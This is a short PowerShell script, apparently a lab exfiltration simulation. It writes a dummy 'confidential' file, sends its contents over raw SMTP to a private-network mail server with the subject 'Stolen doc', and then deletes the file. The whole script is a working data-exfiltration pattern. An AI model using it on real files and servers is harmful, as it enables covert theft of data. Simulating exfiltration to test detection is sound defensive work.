$smtpServer = "10.165.149.16"
$port = 25
$file = "C:\Lab\secret_doc.txt"
"Confidential test data" | Out-File $file

try {
    $client = New-Object System.Net.Sockets.TcpClient($smtpServer, $port)
    $stream = $client.GetStream()
    $reader = New-Object System.IO.StreamReader($stream)
    $writer = New-Object System.IO.StreamWriter($stream)
    $writer.AutoFlush = $true

    $reader.ReadLine() | Out-Null # Greeting
    
    $writer.WriteLine("EHLO test")
    $writer.WriteLine("MAIL FROM:<a@a.com>")
    $writer.WriteLine("RCPT TO:<b@b.com>")
    $writer.WriteLine("DATA")
    $writer.WriteLine("Subject: Stolen doc")
    $writer.WriteLine("") # Empty line between headers and body
    $writer.WriteLine((Get-Content $file))
    $writer.WriteLine(".")
    $writer.WriteLine("QUIT")
    $client.Close()
    Write-Host "[+] Email sent!" -ForegroundColor Green
} catch {
    Write-Host "[-] Error: $($_.Exception.Message)" -ForegroundColor Red
} finally {
    Remove-Item $file -ErrorAction SilentlyContinue
}
